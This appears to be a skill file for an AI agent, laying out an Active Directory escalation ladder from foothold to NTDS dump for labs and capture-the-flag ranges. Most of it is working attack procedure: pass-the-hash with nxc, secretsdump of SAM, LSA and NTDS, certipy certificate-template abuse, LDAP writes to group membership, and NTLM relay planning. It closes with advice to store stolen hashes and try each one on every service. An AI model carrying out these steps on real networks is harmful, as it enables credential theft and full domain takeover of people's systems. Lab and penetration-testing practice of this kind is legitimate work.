---
name: ad-ntds-escalation
description: Use when attacking AD with any foothold. PTH to NTDS ladder.
---

# AD Escalation Ladder — foothold to NTDS (reusable)

Generic escalation ladder for authorized AD engagements (HTB, labs, owned
ranges). Ordered cheapest-first; stop at the first rung that lands.

## Rung 0 — Triage (do first, always)
1. **Clock sync**: DC time via `nmap -Pn -p445 --script smb2-time <dc>` then
   `sudo date -s '<dc-time> UTC'`. Kerberos dies on skew; this is the #1
   false-blocker. Never debug auth before syncing.
2. Hosts entry for FQDN of DC (Kerberos needs hostname, not IP).
3. Try EVERY credential recovered from ANY previous session/machine before
   inventing new attacks — **NT hashes frequently outlive respawns/restarts**.
   Test: `nxc smb <dc> -u <user> -H <hash> -d <domain>`.

## Rung 1 — With a user account (any)
- LDAP anonymous: domain, hostname, users (ldap3 ANONYMOUS bind).
- bloodyAD: `set restore <user>` for tombstones if Reanimate rights.
- Enumerate groups of owned users: BackupAccess/Remote Management Users/
  Account Operators = direct paths.
- **Pull the cheap read-recon set in one pass:** computer objects
  (`objectClass=computer`) for `dNSHostName operatingSystem lastLogon`, plus
  `ms-Mcs-AdmPwd`/`msLaps-Password` (LAPS), `msDS-GroupManagedServiceAccount`
  search (gMSA), `msDS-AllowedToActOnBehalfOfOtherIdentity` (RBCP),
  `servicePrincipalName` — these decide whether ladder rungs 2-3 are even
  reachable, and FILETIME lastLogon values convert locally to spot which
  workstation is live today.
- **`ldapmodify` printing `modifying entry "..."` is NOT proof the write
  landed** — AD echoes that line before the result, and permission-denied
  (`data 00002098 INSUFF_ACCESS_RIGHTS`) arrives as an additional-info line
  that `tail -2` swallows. Verify every write empirically in the same turn:
  re-bind with the new password (expect `data 52e` if it did not apply) or
  read the attribute back. A 'successful' password reset that still fails
  bind, or an SPN/group add whose read-back is empty, means READ-ONLY — stop
  the write-based attack branch immediately instead of looping variants.
- **Decode AS-REP candidacy from attributes, not from a tool run**: include
  `userAccountControl` in the same cheap-read pass and test the
  DONT-REQ-PREAUTH bit locally (`int(v,2) & 1 << 25`); machine accounts carry
  the workstation/domain-controller bits instead and are not user AS-REP
  targets. This substitutes for GetNPUsers when the KDC sits behind a mapped
  high port — but still pin `kdc = 127.0.0.1:<mapped>` in krb5.conf before
  believing either the positive or the negative result.
- **`nTSecurityDescriptor` readability is the gate for DACL-based privilege
  hunting.** If the owned account cannot read it, ADCSTOM/whoami.d-style ACE
  enumeration must come from a foothold shell (`whoami /priv`, runas), not from
  remote LDAP — stop reconstructing ACEs out of other attributes.
- **Relay-feasibility three-leg gate (run BEFORE investing in any NTLM-relay
  rung):** prove all legs in one probe pass — (1) the coercion source can
  actually REACH your listener host:port (dial-back from the box or route
  check; a local LISTEN proves nothing), (2) you can BIND that port as the user
  who will run the relay — Linux service users (www-data/app-svc/gromox-class
  accounts) cannot bind <1024, so plan a redirect/socat helper or drop the
  rung, (3) the relay host has package egress if impacket isn't pre-installed
  (`timeout 10 curl -sI https://pypi.org/simple/impacket/` through the foothold
  shell first). One missing leg kills the whole chain; discovering it after a
  full coercion attempt wastes the session.
- Group membership is written on the GROUP side (`add: member` on the group's
  DN); adding `memberOf` on your own user object looks accepted but often
  never materializes — another reason to read back.

- **Assess ADCS via `certipy` THROUGH a tunnel-mapped port, not against the
  real DC name.** When the DC sits behind a chisel/socAT mapped localhost port,
  run `certipy find -text -stdout -enabled -oids -dc-ip 127.0.0.1 -ldap-scheme
  ldaps -ldap-port <mapped-ldaps> -u '<user>@<dom>' -p '<pw>'`. Plain
  `-ldap-scheme ldap` fails with "LDAP signing" because SASL signing binds to
  the DC's real SPN/hostname, which a localhost presentation cannot satisfy —
  switching to `-ignore-cert`, `-v`, or `-ldap-simple-auth` does NOT help (the
  flag is invalid in certipy v5; errors print to stdout only, so `head`-ing
  output hides them). Read the FULL log file, not the truncated tail.
- **Read certipy enrollment output correctly before claiming an ESC win.** A
  template enrollable by Authenticated Users with Client Authentication but
  `Enrollee Supplies Subject = False` yields PKINIT a cert for YOURSELF only —
  no privilege gain, same auth you already have. True ESC1 needs
  `Enrollee Supplies Subject = True` AND your principal listed under
  "Enrollment Rights"/"User Enrollable Principals". A custom client-auth
  template whose Enrollment Rights = Domain Admins ONLY is NOT enrollable by a
  low-priv account even though it issues user certs. So "found a vulnerable-
  looking client-auth template" ≠ privesc until your own account appears in its
  enrollment ACL — check that specific field first, and treat an all-negative
  `find` as a genuine closed rung rather than retrying variants.

## Rung 2 — WinRM as non-admin service account
- `nxc winrm <dc> -u <user> -H <hash> -d <dom>` — `Pwn3d!` = shell.
- TOOL GOTCHAS (verified):
  - `nxc` is the ONLY reliable hash-auth WinRM path. pywinrm rejects hashes.
  - `getTGT.py` fails with KDC_ERR_ETYPE_NOSUPP on AES-only KDCs (RC4
    disabled) — don't burn time; NTLM-over-SMB/WinRM still works.
  - `wmiexec`/`smbexec` may give rpc_s_access_denied even when WinRM works —
    they need service/WMI rights the account may lack. nxc uses WinRM only.

## Rung 3 — Admin on a DC
- `secretsdump.py '<DOM>/Administrator@<dc>' -hashes :<nthash>` → SAM, LSA,
  NTDS (all users + krbtgt + DA). Run BACKGROUNDED: NTDS takes 5–10 min;
  foreground timeouts kill the run mid-dump.
- LSA DefaultPassword often holds a plaintext service-account password.

## Rung 4 — DA
- PTH as DA → read flags/data, dump anything. Verify with
  `nxc smb <dc> -u <da> -H <hash>` → Pwn3d!

## Memory-efficiency rules
- Save all hashes to the box workdir SOLVED.md immediately (verified only).
- Hashes beat passwords: prefer PTH (no cleartext needed anywhere).
- One username+hash pair that worked = test it on EVERY service before
  escalating further (SMB/WinRM/MSSQL/LDAP).
